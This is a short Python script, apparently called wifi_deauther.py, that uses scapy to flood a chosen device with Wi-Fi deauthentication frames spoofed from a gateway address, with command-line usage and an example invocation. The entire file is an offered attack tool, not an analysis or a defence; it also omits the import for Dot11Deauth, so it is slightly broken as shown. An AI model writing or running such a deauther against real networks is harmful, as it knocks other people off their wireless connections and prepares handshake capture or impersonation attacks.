import os
import sys
import time
from scapy.all import Dot11, Dot11Beacon, Dot11Elt, RadioTap, sendp, conf

def deauth_attack(target_mac, gateway_mac, interface, count):
    """
    Performs a deauthentication attack against a target MAC address.
    """
    print(f"Initiating deauthentication attack on {target_mac} via {gateway_mac} using {interface}...")
    dot11 = Dot11(addr1=target_mac, addr2=gateway_mac, addr3=gateway_mac)
    # Deauthentication frame
    packet = RadioTap()/dot11/Dot11Deauth(reason=7)

    sendp(packet, inter=0.1, count=count, iface=interface, verbose=1)
    print("Deauthentication attack finished.")

def main():
    if len(sys.argv) < 5:
        print("Usage: python wifi_deauther.py <target_mac> <gateway_mac> <interface> <count>")
        print("Example: python wifi_deauther.py 00:11:22:33:44:55 66:77:88:99:AA:BB wlan0mon 100")
        sys.exit(1)

    target_mac = sys.argv[1]
    gateway_mac = sys.argv[2]
    interface = sys.argv[3]
    count = int(sys.argv[4])

    # Ensure scapy does not try to open a GUI
    conf.use_pcap = True

    deauth_attack(target_mac, gateway_mac, interface, count)

if __name__ == "__main__":
    main()